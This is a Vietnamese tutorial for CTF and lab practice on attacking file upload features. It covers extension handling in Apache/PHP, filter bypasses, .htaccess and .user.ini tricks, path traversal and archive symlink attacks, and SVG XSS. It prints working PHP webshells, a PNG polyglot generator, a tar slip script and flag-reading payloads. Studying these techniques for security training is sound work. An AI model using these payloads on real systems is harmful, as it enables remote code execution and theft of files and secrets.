# File Upload

Chức năng tải tệp lên là cửa ngõ RCE kinh điển. Chỉ cần đưa được lên server một tệp mà web server **chạy như mã** (thường là PHP), bạn có ngay một webshell. Kể cả khi không chạy được mã, tệp tải lên vẫn còn nhiều đất dụng võ: XSS qua tệp SVG, HTML; ghi đè tệp quan trọng bằng tên tệp có `../`; đọc tệp bất kỳ bằng tệp nén chứa symlink.

![Các lớp kiểm tra của một chức năng tải lên](hinh-anh/cac-lop-kiem-tra.svg)

> **Môi trường đã chạy thử:** PHP 8.3 với Apache 2.4 (image `php:8.3-apache`), PHP 8.4 với Apache 2.4.72 cài từ gói của Debian, PHP-FPM 8.3 với Nginx, Python 3.12 và 3.14 với Flask 3.1, `unzip` và GNU tar 1.35 trên Debian, Chromium 156. Mọi kết quả trong bảng đều đã chạy, chỗ nào chưa thử sẽ ghi rõ. Mục [Lấy flag](#lấy-flag) chạy trên một lab cất flag thật ở tệp, biến môi trường và mã nguồn PHP.

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Phát hiện nhanh](#phát-hiện-nhanh)
- [Đuôi tệp nào được chạy?](#đuôi-tệp-nào-được-chạy)
- [Vượt kiểm tra đuôi tệp](#vượt-kiểm-tra-đuôi-tệp)
- [Vượt kiểm tra Content-Type](#vượt-kiểm-tra-content-type)
- [Vượt kiểm tra nội dung tệp](#vượt-kiểm-tra-nội-dung-tệp)
- [Tải lên tệp cấu hình](#tải-lên-tệp-cấu-hình)
- [Tên tệp có ../](#tên-tệp-có-)
- [Tệp nén: zip slip và symlink](#tệp-nén-zip-slip-và-symlink)
- [Không chạy được mã thì làm gì?](#không-chạy-được-mã-thì-làm-gì)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Lấy flag](#lấy-flag)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

## Hiểu nhanh lỗ hổng

Một chức năng đổi ảnh đại diện viết bằng PHP:

```php
$ten = $_FILES['avatar']['name'];
move_uploaded_file($_FILES['avatar']['tmp_name'], "uploads/" . $ten);
```

Bạn tải lên tệp `shell.php` với nội dung:

```php
<?php system($_GET['c']); ?>
```

rồi mở `/uploads/shell.php?c=id`. Apache thấy đuôi `.php` nên giao tệp cho PHP chạy, và lệnh `id` chạy trên server.

Điểm mấu chốt: **web server quyết định tệp nào được chạy, dựa vào cấu hình** (thường là đuôi tệp). Mọi kỹ thuật trong trang này xoay quanh câu hỏi: làm sao đưa được một tệp mà server sẽ chạy vào thư mục server phục vụ, trong khi ứng dụng cố ngăn bạn.

Webshell ngắn hơn khi bị giới hạn độ dài: ``<?=`$_GET[0]`?>`` (dấu backtick chạy lệnh shell, `<?=` in kết quả ra).

## Dấu hiệu nhận biết

**Tính năng hay dính:**

- Ảnh đại diện, ảnh bìa, ảnh sản phẩm.
- Đính kèm tệp trong ticket hỗ trợ, bình luận, tin nhắn.
- Nhập dữ liệu (CSV, Excel), nhập giao diện hoặc plugin dạng `.zip`.
- Chuyển đổi tài liệu, nén ảnh, tạo ảnh thu nhỏ.

**Thông tin cần ghi lại sau mỗi lần tải lên:** tệp được lưu ở đâu (xem phản hồi, thẻ `<img src=...>`, mã JavaScript), tên tệp có được giữ nguyên không, đuôi có bị đổi không, và tệp được phục vụ từ cùng tên miền hay một tên miền khác.

## Phát hiện nhanh

Dùng nội dung thử vô hại này thay cho webshell:

```php
<?php echo "RCE-" . "OK"; ?>
```

Nếu tệp được chạy, bạn thấy `RCE-OK`. Nếu không, bạn thấy nguyên văn mã nguồn, có dấu `"` và dấu chấm ở giữa nên không thể nhầm. Sau đó thử lần lượt, mỗi lần chỉ đổi **một** thứ để biết ứng dụng kiểm tra cái gì:

1. Tải một ảnh hợp lệ, ghi lại đường dẫn và tên tệp được lưu.
2. Đổi tên thành `test.php`, nội dung vẫn là ảnh. Bị chặn nghĩa là **đuôi tệp** bị kiểm tra.
3. Giữ tên `test.png`, đổi nội dung thành đoạn mã thử. Bị chặn nghĩa là **nội dung** bị kiểm tra.
4. Đổi `Content-Type` của phần tệp trong request (trong Burp). Kết quả thay đổi nghĩa là **Content-Type** bị kiểm tra.
5. Mở tệp đã tải lên: được chạy, hiện nguyên văn, hay bị tải về?

## Đuôi tệp nào được chạy?

Câu trả lời phụ thuộc cấu hình server, và hai cấu hình hay gặp nhất cho kết quả khác nhau:

| Đuôi | Image Docker chính thức `php:apache` | Apache và PHP cài từ gói của Debian, Ubuntu |
|---|---|---|
| `.php` | Chạy | Chạy |
| `.phtml` | Hiện nguyên văn | **Chạy** |
| `.phar` | Hiện nguyên văn | **Chạy** |
| `.php5`, `.php7`, `.pht` | Hiện nguyên văn | Hiện nguyên văn |
| `.phps` | Hiện nguyên văn | Bị cấm (403) |
| `.PHP`, `.pHp` | Hiện nguyên văn | Hiện nguyên văn |
| `.php.jpg` | Hiện nguyên văn | Hiện nguyên văn |

Lý do nằm ở dòng cấu hình. Image Docker chính thức chỉ có `<FilesMatch \.php$>`. Gói của Debian dùng `<FilesMatch ".+\.ph(?:ar|p|tml)$">`, nên thêm được `.phtml` và `.phar`. Cả hai đều phân biệt hoa thường, nên `.pHp` không chạy trên Linux. Đuôi cuối cùng là `.php` thì luôn chạy, ví dụ `anh.jpg.php` (đã thử).

Các cấu hình đời PHP 5 còn chạy cả `.php3`, `.php4`, `.php5`, `.pht` (chưa thử). Gặp server cũ thì đừng bỏ qua chúng.

**Đuôi kép `.php.jpg`** chỉ chạy khi server cấu hình bằng `AddHandler`:

```apache
AddHandler application/x-httpd-php .php
```

`AddHandler` gắn cho mọi tệp có `.php` **ở bất kỳ vị trí nào** trong chuỗi đuôi, không chỉ đuôi cuối. Khi thử với dòng cấu hình này, `shell.php.jpg`, `shell.php.xyz` và `shell.php.png.jpg` đều chạy.

## Vượt kiểm tra đuôi tệp

**Danh sách đen (chặn một số đuôi):** thử các đuôi mà server chạy nhưng danh sách quên chặn. Ví dụ với bộ lọc chặn `php`, `php3`, `php4`, `php5`, `phtml` (có chuyển về chữ thường), kết quả thử cho thấy `.phar`, `.php7`, `.pht`, `.php.jpg` đều lọt qua. Nhưng nhớ là **lọt qua bộ lọc mới được một nửa**: `.phar` chỉ chạy trên cấu hình kiểu Debian, `.php.jpg` chỉ chạy khi có `AddHandler`. Đối chiếu với bảng ở trên.

**Danh sách trắng (chỉ cho phép `.jpg`, `.png`...):** không có đuôi PHP nào lọt qua được. Các hướng còn lại:

- Tải lên tệp cấu hình để biến `.jpg` thành tệp chạy được, xem [Tải lên tệp cấu hình](#tải-lên-tệp-cấu-hình).
- Server có `AddHandler` thì dùng đuôi kép `shell.php.jpg`.
- Có thêm lỗi LFI thì include thẳng tấm ảnh chứa mã, xem [Từ LFI lên RCE](../Path-Traversal-LFI/LFI-Len-RCE.md#tải-tệp-lên-rồi-include).

**Những mẹo cũ ít tác dụng ngày nay:**

| Mẹo | Thực tế |
|---|---|
| `shell.php%00.jpg` (null byte) | Chỉ ăn khi backend giải mã `%00` rồi cắt tên tại byte null lúc lưu tệp, còn lại `shell.php`. PHP 8 từ chối mọi đường dẫn chứa byte null (đã thử với hàm đọc tệp). Backend viết bằng ngôn ngữ khác thì vẫn nên thử |
| `shell.pHp` | Chỉ vượt được bộ lọc phân biệt hoa thường, mà server Linux cũng không chạy nó (đã thử cả hai cấu hình) |
| `shell.php.` hoặc `shell.php ` (dấu chấm, dấu cách ở cuối) | Chỉ có tác dụng trên Windows, vì Windows tự bỏ chúng khi lưu tệp (chưa thử) |

**Kiểm tra chỉ nằm ở JavaScript phía trình duyệt:** bỏ qua bằng cách sửa request trong Burp.

## Vượt kiểm tra Content-Type

Nhiều ứng dụng kiểm tra `$_FILES['f']['type']` của PHP (hay `file.mimetype` của Flask). Giá trị này chỉ là header `Content-Type` của phần tệp trong request, **do bạn tự gửi**. Sửa trong Burp:

```http
Content-Disposition: form-data; name="f"; filename="shell.php"
Content-Type: image/png

<?php system($_GET['c']); ?>
```

Kết quả thử: gửi `Content-Type: application/x-php` bị chặn, đổi thành `image/png` thì tệp được lưu và chạy.

## Vượt kiểm tra nội dung tệp

**Thêm "magic bytes" vào đầu tệp.** Hàm `getimagesize()` và `finfo` của PHP nhận diện loại tệp qua vài byte đầu. Sáu ký tự `GIF89a` là đủ để cả hai coi tệp là ảnh GIF (đã thử):

```bash
printf 'GIF89a<?php system($_GET["c"]); ?>' > shell.php
```

Kết quả thử: qua được `getimagesize()`, và khi mở thì trang in `GIF89a` rồi đến kết quả lệnh.

**Ảnh PNG thật, mã nằm trong phần chú thích.** Khi ứng dụng kiểm tra kỹ hơn (đọc kích thước, mở bằng thư viện ảnh), hãy dùng một ảnh hợp lệ hoàn toàn. Script dưới đây tạo ảnh PNG 1x1 điểm ảnh, mã PHP nằm trong chunk `tEXt`:

```python
import struct, sys, zlib

payload = b'<?php system($_GET["c"]); ?>'   # mã PHP muốn chèn


def chunk(loai, du_lieu):
    return struct.pack(">I", len(du_lieu)) + loai + du_lieu + struct.pack(">I", zlib.crc32(loai + du_lieu))


png = (b"\x89PNG\r\n\x1a\n"
       + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0))   # ảnh 1x1 điểm ảnh, RGB
       + chunk(b"tEXt", b"Comment\x00" + payload)                       # mã PHP nằm trong phần chú thích
       + chunk(b"IDAT", zlib.compress(b"\x00\xff\x00\x00"))
       + chunk(b"IEND", b""))
open(sys.argv[1] if len(sys.argv) > 1 else "anh.png", "wb").write(png)
```

Kết quả thử: `getimagesize()` trả về ảnh 1x1 `image/png`, `finfo` cũng nhận là `image/png`. Lưu với đuôi `.php` thì chạy lệnh được, lưu với đuôi `.png` thì include qua LFI cũng chạy.

Ảnh JPG cũng làm tương tự với `exiftool -Comment='<?php system($_GET["c"]); ?>' anh.jpg` (chưa thử).

**Ảnh bị xử lý lại** (đổi kích thước, nén lại bằng thư viện GD hay ImageMagick): phần chú thích bị xoá, mã mất theo. Có kỹ thuật giấu mã vào chính dữ liệu điểm ảnh sao cho sống sót qua bước xử lý, nhưng phức tạp và repo chưa thử. Gặp trường hợp này, hãy kiểm tra xem ứng dụng có lưu cả bản gốc không.

## Tải lên tệp cấu hình

### .htaccess (Apache)

Apache đọc tệp `.htaccess` trong từng thư mục và áp dụng cấu hình trong đó. Tải được `.htaccess` vào thư mục upload là bạn tự quyết định đuôi nào được chạy. Các nội dung sau đều đã thử thành công, mỗi cái là một cách:

| Nội dung `.htaccess` | Tác dụng |
|---|---|
| `AddType application/x-httpd-php .jpg` | Tệp `.jpg` trong thư mục chạy như PHP |
| `AddHandler application/x-httpd-php .jpg` | Như trên |
| `<FilesMatch "\.jpg$">` xuống dòng `SetHandler application/x-httpd-php` xuống dòng `</FilesMatch>` | Như trên |
| `SetHandler application/x-httpd-php` | **Mọi** tệp trong thư mục chạy như PHP |
| `php_value auto_prepend_file "/flag.txt"` | Mọi trang PHP trong thư mục in nội dung `/flag.txt` ở đầu trang. Không cần tải thêm tệp nào, nhưng thư mục phải có sẵn một tệp `.php` |

Cách làm: tải lên tệp tên `.htaccess` với một trong các nội dung trên, sau đó tải `shell.jpg` chứa mã PHP, rồi mở `/uploads/shell.jpg?c=id`.

Điều kiện:

- Server phải cho phép `.htaccess` ghi đè cấu hình (`AllowOverride`). Image Docker chính thức của PHP để `AllowOverride All` (đã thử). Apache cài từ gói của Debian lại để `AllowOverride None` cho `/var/www/`, nên `.htaccess` bị bỏ qua hoàn toàn.
- `php_value` chỉ dùng được khi PHP chạy dưới dạng module của Apache (mod_php), như image Docker chính thức.
- Ứng dụng phải giữ nguyên tên `.htaccess`. Nhiều ứng dụng đổi tên tệp hoặc từ chối tên không có phần trước dấu chấm.

### .user.ini (PHP-FPM)

Với Nginx thì `.htaccess` vô dụng, nhưng PHP-FPM có cơ chế tương tự: tệp `.user.ini` trong một thư mục áp dụng thiết lập PHP cho các script chạy từ thư mục đó.

```ini
auto_prepend_file=shell.jpg
```

Tải lên `.user.ini` với nội dung trên, rồi `shell.jpg` chứa mã PHP. Mỗi khi một tệp `.php` bất kỳ **trong cùng thư mục** được gọi, PHP chạy `shell.jpg` trước. Đã thử với Nginx và PHP-FPM 8.3: gọi `index.php` của thư mục upload thì thấy kết quả của `shell.jpg` in ra trước nội dung trang.

Lưu ý:

- Thư mục upload phải có sẵn ít nhất một tệp `.php` được gọi tới (ví dụ `index.php`).
- PHP lưu đệm `.user.ini` tối đa 300 giây (`user_ini.cache_ttl`). Chưa thấy tác dụng thì đợi vài phút rồi thử lại, đừng gửi request liên tục.
- Muốn in thẳng flag thì thay `shell.jpg` bằng `/flag.txt`.

**Mẹo `cgi.fix_pathinfo` cũ** (`/uploads/anh.jpg/x.php` khiến `anh.jpg` chạy như PHP): PHP-FPM hiện đại trả `Access denied.` nhờ thiết lập `security.limit_extensions` (đã thử). Chỉ còn trên hệ thống rất cũ.

## Tên tệp có ../

Thay vì đổi đuôi, hãy đổi **chỗ lưu**: sửa `filename="../shell.php"` trong request.

| Cách ứng dụng lưu tệp | Kết quả thử |
|---|---|
| PHP dùng `$_FILES['f']['name']` | An toàn: PHP tự cắt còn `shell.php` |
| PHP 8.1+ dùng `$_FILES['f']['full_path']` | **Giữ nguyên `../`**, ghi được ra ngoài thư mục upload, kể cả vào `/tmp` |
| Flask: `f.save(os.path.join(UPLOAD, f.filename))` | **Giữ nguyên `../`**. Tên tuyệt đối như `/tmp/abs.txt` còn ghi thẳng vào `/tmp`, vì `os.path.join` bỏ phần trước khi gặp đường dẫn tuyệt đối |
| Flask dùng `secure_filename(f.filename)` | An toàn: `../../app.py` thành `app.py` |

Ghi được ra ngoài rồi thì ghi gì? Với PHP, ghi `shell.php` vào thư mục gốc của web là xong. Với Python, Node.js, tệp tải lên không tự chạy, nên hãy nghĩ tới việc **ghi đè**:

- Tệp template (`templates/index.html`) bằng nội dung chứa payload [SSTI](../Server-Side-Template-Injection/README.md) (chưa thử).
- Tệp `.py` của ứng dụng khi Flask chạy ở chế độ debug: bộ tự nạp lại sẽ chạy mã mới của bạn (chưa thử).
- Tệp JavaScript tĩnh mà mọi người dùng đều tải, để có XSS.

## Tệp nén: zip slip và symlink

Ứng dụng cho tải lên tệp `.zip` hoặc `.tar` rồi tự giải nén là một cơ hội lớn. Có hai hướng:

- **Zip slip:** đặt tên mục trong tệp nén là `../../tmp/x` để khi giải nén thì tệp rơi ra ngoài thư mục đích.
- **Symlink:** cho vào tệp nén một liên kết tượng trưng trỏ tới `/flag.txt`. Sau khi giải nén, bạn mở tệp đó qua ứng dụng, server đi theo liên kết và trả về nội dung flag.

Kết quả thử với từng cách giải nén:

| Cách giải nén | Mục `../../tmp/x` | Symlink tới `/flag.txt` |
|---|---|---|
| Python `zipfile` (3.12 và 3.14) | Bị chặn, tệp nằm trong thư mục đích | Không giữ, thành tệp thường chứa chữ `/flag.txt` |
| Python `tarfile` 3.12 | **Ghi ra ngoài** (chỉ có cảnh báo `DeprecationWarning`) | **Giữ symlink**, đọc ra flag |
| Python `tarfile` 3.14 | Bị chặn (`OutsideDestinationError`) | Bị chặn (`AbsoluteLinkError`) |
| Lệnh `unzip` | Bị bỏ phần `../` | **Giữ symlink**, đọc ra flag |
| Lệnh `tar` (GNU tar 1.35) | Bị từ chối | **Giữ symlink**, đọc ra flag |

Bảng cho thấy **symlink là hướng chắc ăn nhất**: chỉ Python `zipfile` và `tarfile` từ 3.14 chặn được. Tạo tệp nén chứa symlink:

```bash
ln -s /flag.txt link.txt
zip --symlinks evil.zip link.txt     # với ứng dụng nhận .zip
tar cf evil.tar link.txt             # với ứng dụng nhận .tar
```

Nhớ tham số `--symlinks`, thiếu nó thì `zip` nén nội dung tệp mà symlink trỏ tới (trên máy bạn) thay vì chính symlink. Không biết flag nằm đâu thì trỏ tới `/proc/self/environ` hoặc `/proc/self/cwd/app.py` trước để đọc mã nguồn.

Tạo tệp tar có mục `../` bằng Python (dành cho ứng dụng giải nén bằng `tarfile` trước 3.14):

```python
import io, tarfile

with tarfile.open("slip.tar", "w") as t:
    du_lieu = b"<?php system($_GET['c']); ?>"
    muc = tarfile.TarInfo("../../../../var/www/html/shell.php")   # vị trí muốn ghi
    muc.size = len(du_lieu)
    t.addfile(muc, io.BytesIO(du_lieu))
```

## Không chạy được mã thì làm gì?

**XSS bằng tệp SVG hoặc HTML.** Kiểm thử cho thấy Apache trả `.svg` với `Content-Type: image/svg+xml` và `.html` với `text/html`. Một tệp SVG như sau, khi **mở trực tiếp** bằng trình duyệt, chạy JavaScript trên đúng tên miền của trang (đã thử trên Chromium):

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>
```

Hiển thị qua thẻ `<img src="anh.svg">` thì script **không** chạy (đã thử). Vậy bạn cần gửi thẳng đường dẫn tệp SVG cho bot admin, xem [XSS: Lấy dữ liệu qua bot](../XSS/Lay-Du-Lieu.md). Tệp tải lên cùng tên miền còn giúp vượt CSP `script-src 'self'`, xem [XSS: Vượt CSP](../XSS/CSP.md).

**Các hướng khác:**

- Kết hợp với LFI: include tấm ảnh chứa mã, xem [Từ LFI lên RCE](../Path-Traversal-LFI/LFI-Len-RCE.md#tải-tệp-lên-rồi-include).
- Tệp nén với wrapper `phar://` của PHP, xem [Wrapper của PHP](../Path-Traversal-LFI/PHP-Wrappers.md#tệp-nén-với-phar-và-zip).
- Server đọc nội dung tệp XML, SVG, DOCX, XLSX: thử XXE (trang XXE sẽ có ở đợt 2).

## Khi không thấy kết quả

- **Không biết tệp nằm ở đâu:** xem lại phản hồi của request tải lên, mã HTML, mã JavaScript. Các thư mục hay gặp: `/uploads/`, `/upload/`, `/files/`, `/static/uploads/`, `/images/`, `/media/`. Tên bị đổi ngẫu nhiên thì đọc mã nguồn (nếu có lỗi đọc tệp) để biết quy tắc đặt tên.
- **Tệp hiện nguyên văn mã nguồn:** server không chạy đuôi đó. Thử đuôi khác theo bảng [Đuôi tệp nào được chạy?](#đuôi-tệp-nào-được-chạy), hoặc tải lên tệp cấu hình.
- **Tệp bị tải về thay vì hiển thị:** server gửi `Content-Disposition: attachment`, chỉ còn hướng chạy mã phía server hoặc ghi đè.
- **Thư mục upload trả 403 với mọi tệp PHP:** có thể đã có sẵn một `.htaccess` tắt PHP ở đó. Nếu tải được tệp tên `.htaccess`, tệp của bạn sẽ ghi đè tệp cũ.
- **Tệp biến mất ngay sau khi tải lên** (ứng dụng lưu, kiểm tra, rồi mới xoá): khai thác cần gửi dồn dập request để chạy tệp trước khi bị xoá. Repo không hướng dẫn cách này vì nó tạo tải lớn cho server.

## Lấy flag

`<?php system($_GET["c"]); ?>` chạy được mới là nửa đường. Mục này chọn sẵn nội dung tệp tải lên sao cho **một lần mở là in ra flag**, kể cả khi bạn chưa biết tên tệp flag. Mọi dòng đã chạy trên PHP 8.3 với Apache (image chính thức), với một trang tải lên chặn mọi đuôi PHP nhưng quên chặn `.htaccess`. Flag thật được cất ở tệp gốc, tệp tên ngẫu nhiên, tệp gắn từ ngoài vào, biến môi trường và mã nguồn PHP.

### Webshell in luôn flag

Thay vì webshell chờ lệnh, tải lên một tệp tự đi tìm flag:

```php
<?php echo shell_exec('head -n 50 /flag* 2>&1; ls -la /'); ?>
```

Kết quả thử: in cả ba tệp flag (mỗi tệp có dòng tiêu đề `==> /flag.txt <==` do `head` thêm vào khi đọc nhiều tệp), rồi đến danh sách thư mục gốc để bạn thấy những tệp có tên lạ.

Server tắt các hàm chạy lệnh (`disable_functions` chặn `system`, `shell_exec`...)? Dùng hàm PHP thuần, không cần shell:

```php
<?php foreach (glob('/*flag*') as $f) echo $f, ': ', file_get_contents($f), "\n"; echo getenv('FLAG'), "\n"; echo implode(' ', scandir('/')); ?>
```

Kết quả thử: in nội dung mọi tệp `/*flag*`, biến môi trường `FLAG`, rồi danh sách thư mục gốc. Dòng này cũng là cách đọc biến môi trường khi `/proc/self/environ` bị chặn.

Hai tệp trên tải lên với đuôi được chạy như PHP. Ở lab, đuôi `.jpg` chạy được sau khi tải lên `.htaccess` chứa `AddType application/x-httpd-php .jpg`, xem [.htaccess](#htaccess-apache).

### Chỉ tải được .htaccess, không tải được mã

Thư mục tải lên có sẵn một tệp `.php` (thường là `index.php`) thì `auto_prepend_file` bắt PHP đọc một tệp bất kỳ trước khi chạy trang đó:

| Nội dung `.htaccess` | Mở `/uploads/index.php` thấy gì (đã thử) |
|---|---|
| `php_value auto_prepend_file "/flag_7c1e9a2b.txt"` | Flag nằm ngay đầu trang |
| `php_value auto_prepend_file "php://filter/convert.base64-encode/resource=/var/www/html/flag.php"` | Base64 của mã nguồn `flag.php`, giải ra thấy `$flag = '...'` |

Dòng thứ hai dành cho flag cất trong biến PHP: prepend thẳng `flag.php` thì mã chạy mà không in gì, còn qua `php://filter` thì bạn đọc được mã. Cách này cần biết tên tệp flag. Chưa biết thì prepend `/proc/self/mountinfo` để tìm tệp gắn từ ngoài vào, như ở [LFI: tìm tên tệp](../Path-Traversal-LFI/README.md#bước-2-tìm-tên-tệp-khi-không-liệt-kê-được-thư-mục).

Mỗi lần tải `.htaccess` mới sẽ ghi đè tệp cũ, nên cứ đổi nội dung và tải lại.

### Các tình huống khác

- **Chỉ tải được tệp nén:** symlink tới `/flag.txt`, xem [Tệp nén](#tệp-nén-zip-slip-và-symlink). Không biết tên tệp flag thì symlink tới `/proc/self/mountinfo` trước.
- **Chỉ tải được SVG, HTML:** lấy cookie hoặc nội dung trang admin qua bot, xem [XSS: Lấy flag](../XSS/README.md#lấy-flag).
- **Có shell nhưng không thấy flag ở chỗ quen thuộc:** xem [Tìm và lấy flag](../00-Phuong-Phap/09-Tim-Va-Lay-Flag.md) và [Sau khi có RCE](../00-Phuong-Phap/06-Sau-Khi-Co-RCE.md).

Thi xong thì xoá các tệp bạn đã tải lên (nếu ứng dụng cho phép), để người chơi sau không nhặt được webshell của bạn.

## Luyện tập

- [PortSwigger Web Security Academy: File upload vulnerabilities](https://portswigger.net/web-security/file-upload) (7 lab: không có bảo vệ, Content-Type, ghi ra ngoài thư mục, danh sách đen vượt bằng `.htaccess`, đuôi tệp bị làm rối, ảnh polyglot, race condition).
- DVWA: mục File Upload, ba mức Low, Medium, High.
- Root-Me: "File upload - Double extensions", "File upload - MIME type", "File upload - Null byte", "File upload - Polyglot", "File upload - ZIP".

## Tham khảo

- [PayloadsAllTheThings: Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
- [PortSwigger: File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
- [HackTricks: File Upload](https://hacktricks.wiki/en/pentesting-web/file-upload/index.html)
- [Snyk: Zip Slip](https://security.snyk.io/research/zip-slip-vulnerability)
